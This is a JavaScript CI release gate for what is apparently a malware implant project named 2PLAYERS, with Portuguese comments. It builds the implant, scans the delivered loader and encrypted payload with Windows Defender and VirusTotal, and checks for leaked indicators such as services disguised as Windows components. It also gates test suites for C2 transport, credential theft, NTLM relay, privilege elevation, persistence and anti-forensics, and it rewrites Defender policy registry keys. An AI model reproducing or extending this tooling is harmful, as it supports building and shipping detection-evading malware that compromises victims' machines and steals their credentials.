// language: JavaScript (ESM), file: painel/tools/ci.mjs
// Portão de release do 2PLAYERS: build -> Defender -> VirusTotal (se houver
// chave) -> suítes. Falha o release inteiro no primeiro passo vermelho e grava
// ci-report.json com o resultado de cada etapa.
//
//   node tools/ci.mjs              (build + Defender + suites rápidas)
//   node tools/ci.mjs --full       (+ acceptance, persistência e update A/B)
//   node tools/ci.mjs --sem-build  (só valida artefatos já gerados)

import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const SRC = path.resolve(ROOT, '..', 'SOURCE 2PLAYERS');
const REPORT = path.join(HERE, 'ci-report.json');
const args = process.argv.slice(2);
const FULL = args.includes('--full');
const SEM_BUILD = args.includes('--sem-build');

const etapas = [];
function registrar(nome, ok, detalhe = '', ms = 0) {
  etapas.push({ etapa: nome, ok, detalhe, ms });
  console.log(`${ok ? ' ok ' : 'FAIL'} ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`);
}

function rodar(comando, argumentos, opcoes = {}) {
  const inicio = Date.now();
  const r = spawnSync(comando, argumentos, {
    cwd: opcoes.cwd || ROOT,
    encoding: 'utf8',
    windowsHide: true,
    timeout: opcoes.timeout || 30 * 60 * 1000,
    shell: false,
  });
  const saida = `${r.stdout || ''}${r.stderr || ''}`;
  return { ok: r.status === 0, status: r.status, saida, ms: Date.now() - inicio };
}

function ultimasLinhas(texto, n = 4) {
  return texto.trim().split(/\r?\n/).slice(-n).join(' | ');
}

// ---------------------------------------------------------------- 1. build
if (!SEM_BUILD) {
  console.log('\n[1/4] build do implante');
  const r = rodar('cmd', ['/c', 'build_final.bat'], { cwd: SRC, timeout: 20 * 60 * 1000 });
  registrar('build_final.bat', r.ok && fs.existsSync(path.join(SRC, 'FINALIZAD0.exe')),
    r.ok ? 'FINALIZAD0.exe gerado' : ultimasLinhas(r.saida), r.ms);
  if (!etapas[etapas.length - 1].ok) {
    finalizar();
  }
} else {
  registrar('build_final.bat', true, 'pulado (--sem-build)', 0);
}

// ---------------------------------------------------------------- 2. artefatos
console.log('\n[2/4] artefatos');
{
  const alvos = ['FINALIZAD0.exe', 'STAGE1.exe', 'STAGE1_scrub.exe']
    .map((nome) => path.join(SRC, nome))
    .filter((p) => fs.existsSync(p));
  registrar('artefatos presentes', alvos.length >= 2, `${alvos.length} binário(s)`, 0);
}

// ---------------------------------------------------------------- 2b. fontes
console.log('\n[2b/4] lista de fontes');
{
  const r = rodar(process.execPath, [path.join(HERE, 'verify-sources.mjs'), SRC],
                  { timeout: 60 * 1000 });
  registrar('sources.txt', r.ok, r.ok ? 'lista de fontes ok' : ultimasLinhas(r.saida), r.ms);
}

// ---------------------------------------------------------------- 2c. melhorias
if (process.env.CI_MELHORIAS === '1') {
  console.log('\n[2c/4] comandos novos (ABE/Potato)');
  const r = rodar(process.execPath, [path.join(HERE, 'test-melhorias.mjs')],
                  { timeout: 10 * 60 * 1000 });
  registrar('melhorias', r.ok, r.ok ? 'abe_v20 e potato ok' : ultimasLinhas(r.saida), r.ms);
} else {
  registrar('melhorias', true, 'pulado (defina CI_MELHORIAS=1)', 0);
}

// ---------------------------------------------------------------- 2d. cifra/transporte
console.log('\n[2d/4] cifra, backups e transporte');
for (const suite of ['test-vault.mjs', 'test-vault-rotate.mjs', 'test-restore-drill.mjs', 'test-atrest.mjs', 'test-c2-transport.mjs', 'test-c2-session.mjs', 'test-c2-require.mjs', 'test-mtls-gate.mjs', 'test-tls-pin.mjs', 'test-update-sig.mjs']) {
  const r = rodar(process.execPath, [path.join(HERE, suite)], { timeout: 5 * 60 * 1000 });
  registrar(suite, r.ok, r.ok ? 'ok' : ultimasLinhas(r.saida), r.ms);
}

// ---------------------------------------------------------------- 3. Defender
console.log('\n[3/5] IOCs de frota no binário');
{
  const proibidos = [
    'WinMgmtSvc',
    'SecurityHealthService',
    'WinUpdateHealth',
    'grabber-7c91e3b4',
    'Local\\WinUpdateAgentMutex',
  ];
  // O entregue e' base.exe (loader leve) + payload.bin (estagio cifrado).
  // FINALIZAD0.exe e' o offline aposentado e nao entra mais neste portao.
  const arquivo = [path.join(ROOT, 'data', 'base.exe'), path.join(ROOT, 'data', 'payload.bin')]
    .find((caminho) => fs.existsSync(caminho));
  if (arquivo) {
    const dados = fs.readFileSync(arquivo);
    const ascii = dados.toString('latin1');
    const vazados = proibidos.filter((marca) => {
      const utf16 = Buffer.from(marca, 'utf16le');
      return ascii.includes(marca) || dados.includes(utf16);
    });
    registrar('IOCs de frota ausentes', vazados.length === 0,
      (vazados.length ? 'vazou: ' + vazados.join(', ') : 'nenhum IOC fixo no binário') +
      ' (' + path.basename(arquivo) + ')', 0);
  } else {
    registrar('IOCs de frota ausentes', true, 'base/stage ausente: pulado', 0);
  }
}

console.log('\n[3b/5] estágio cifrado sem MZ');
{
  const stagePath = path.join(ROOT, 'data', 'payload.bin');
  if (fs.existsSync(stagePath)) {
    const dados = fs.readFileSync(stagePath);
    const semMz = dados.length > 16 && !(dados[0] === 0x4d && dados[1] === 0x5a);
    registrar('estágio sem MZ', semMz,
      `payload.bin ${dados.length} B, primeiros bytes ${dados.subarray(0, 2).toString('hex')}`, 0);
  } else {
    registrar('estágio sem MZ', false, 'payload.bin ausente', 0);
  }
  const stageClaro = path.join(ROOT, 'data', 'agent_stage.bin');
  registrar('stage em claro ausente do painel', !fs.existsSync(stageClaro),
    fs.existsSync(stageClaro) ? 'agent_stage.bin ainda presente (MZ)' : 'nenhum MZ de estagio em data/', 0);
}

console.log('\n[4/5] Defender (proxy local de detecção)');
{
  const mp = 'C:\\Program Files\\Windows Defender\\MpCmdRun.exe';
  if (!fs.existsSync(mp)) {
    registrar('Defender', true, 'MpCmdRun ausente: pulado', 0);
  } else {
    // O agente, quando roda em ensaio, pode ter deixado as politicas que
    // desligam o antivirus. CI mede em ambiente limpo: restaura e reinicia.
    rodar('reg', ['delete', 'HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender', '/f']);
    rodar('powershell', ['-NoProfile', '-Command', 'Restart-Service WinDefend -Force']);
    await new Promise((r) => setTimeout(r, 6000));
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-scan-'));
    const scanear = (origem, nome) => {
      const copia = path.join(tmp, nome);
      fs.copyFileSync(origem, copia);
      for (let tentativa = 0; tentativa < 2; ++tentativa) {
        const r = rodar(mp, ['-Scan', '-ScanType', '3', '-File', copia, '-DisableRemediation'],
                        { timeout: 5 * 60 * 1000 });
        if (/found no threats/i.test(r.saida)) return true;
      }
      return false;
    };
    // Portao = o que vai para o cliente: loader leve + blob cifrado do agente.
    let limpo = true;
    let detalhe = '';
    const entregues = [
      [path.join(ROOT, 'data', 'base.exe'), 'base.exe'],
      [path.join(ROOT, 'data', 'payload.bin'), 'payload.bin']
    ].filter(([origem]) => fs.existsSync(origem));
    for (const [origem, nome] of entregues) {
      if (!scanear(origem, nome)) {
        limpo = false;
        detalhe += nome + ' sinalizado; ';
      }
    }
    if (!entregues.length) detalhe = 'base/stage ausente: pulado';
    registrar('Defender (entregue)', limpo, limpo ? (detalhe || 'sem ameaça nos artefatos entregues') : detalhe, 0);
    // Legado/offline: informativo, nao derruba o release.
    let legadoLimpo = true;
    let legadoDetalhe = '';
    for (const nome of ['FINALIZAD0.exe', 'STAGE1.exe']) {
      const origem = path.join(SRC, nome);
      if (!fs.existsSync(origem)) continue;
      if (!scanear(origem, nome)) { legadoLimpo = false; legadoDetalhe += nome + ' sinalizado; '; }
    }
    registrar('Defender (legado/offline)', legadoLimpo,
      legadoLimpo ? 'sem ameaça (informativo)' : legadoDetalhe + ' (informativo)', 0);
    fs.rmSync(tmp, { recursive: true, force: true });
  }
}

// ---------------------------------------------------------------- 4. VirusTotal
console.log('\n[5/5] VirusTotal');
{
  const chave = process.env.VT_API_KEY || '';
  if (!chave) {
    registrar('VirusTotal', true, 'sem VT_API_KEY: pulado (rode vt-gate.mjs com chave)', 0);
  } else {
    const alvo = [path.join(ROOT, 'data', 'base.exe'), path.join(SRC, 'STAGE1.exe')]
      .find((caminho) => fs.existsSync(caminho));
    const r = alvo
      ? rodar(process.execPath, [path.join(HERE, 'vt-gate.mjs'), alvo], { timeout: 15 * 60 * 1000 })
      : { ok: true, saida: 'artefato ausente: pulado', ms: 0 };
    registrar('VirusTotal', r.ok, r.ok ? ultimasLinhas(r.saida, 2) : ultimasLinhas(r.saida, 2), r.ms);
  }
}

// ---------------------------------------------------------------- 5. suítes
console.log('\n[suites]');
const suites = [
  ['capacidades', 'tools/test-capacidades.mjs'],
  ['opsec', 'tools/test-opsec.mjs'],
  ['v31', 'tools/test-v31.mjs'],
  ['v3', 'tools/test-v3.mjs'],
  ['tenants', 'tools/test-tenants.mjs'],
  ['modulos', 'tools/test-module.mjs'],
  ['rbac', 'tools/test-rbac.mjs'],
  ['canario', 'tools/test-canario.mjs'],
  ['token', 'tools/test-token.mjs'],
  ['hardening', 'tools/test-hardening.mjs'],
  ['sono-apc', 'tools/test-sono-apc.mjs'],
  ['privilegios', 'tools/test-privilegios.mjs'],
  ['elevate', 'tools/test-elevate.mjs'],
  ['telegram', 'tools/test-telegram.mjs'],
  ['c2-chain', 'tools/test-c2-chain.mjs'],
  ['credenciais', 'tools/test-credenciais.mjs'],
  ['ntlm', 'tools/test-ntlm.mjs'],
  ['relay-winrm', 'tools/test-relay-winrm.mjs'],
  // Antes rodavam so' na mao' e ficavam fora do portao.
  ['doh', 'tools/test-doh.mjs'],
  ['ntlm-server', 'tools/test-ntlm-server.mjs'],
  ['pack', 'tools/test-pack.mjs'],
  ['relay', 'tools/test-relay.mjs'],
  ['stage', 'tools/test-stage.mjs'],
  ['update-rollback', 'tools/test-update-rollback.mjs'],
];
if (FULL) {
  suites.push(['aceitacao', 'tools/acceptance.mjs']);
  suites.push(['persistencia', 'tools/test-e2e-persist.mjs']);
  suites.push(['servico-supervisor', 'tools/test-service-supervisor.mjs']);
  suites.push(['antiforense', 'tools/test-antiforense.mjs']);
  suites.push(['token-system', 'tools/test-token-system.mjs']);
  suites.push(['abe-debugger', 'tools/test-abe-debugger.mjs']);
  suites.push(['capacidades-vivo', 'tools/test-capacidades-vivo.mjs']);
}
for (const [nome, script] of suites) {
  const r = rodar(process.execPath, [script], { cwd: ROOT, timeout: 20 * 60 * 1000 });
  const resumo = (r.saida.match(/\d+ ok, \d+ falha\(s\)/) || [''])[0];
  registrar(`suite ${nome}`, r.ok, resumo || ultimasLinhas(r.saida, 2), r.ms);
}

finalizar();

function finalizar() {
  const falhas = etapas.filter((e) => !e.ok);
  const relatorio = {
    quando: new Date().toISOString(),
    completo: FULL,
    ok: falhas.length === 0,
    etapas,
  };
  fs.writeFileSync(REPORT, JSON.stringify(relatorio, null, 2));
  console.log('\n' + (relatorio.ok
    ? `APROVADO — ${etapas.length} etapa(s), relatório em ${REPORT}`
    : `REPROVADO — ${falhas.length} falha(s): ` + falhas.map((f) => f.etapa).join(', ')));
  process.exit(relatorio.ok ? 0 : 1);
}
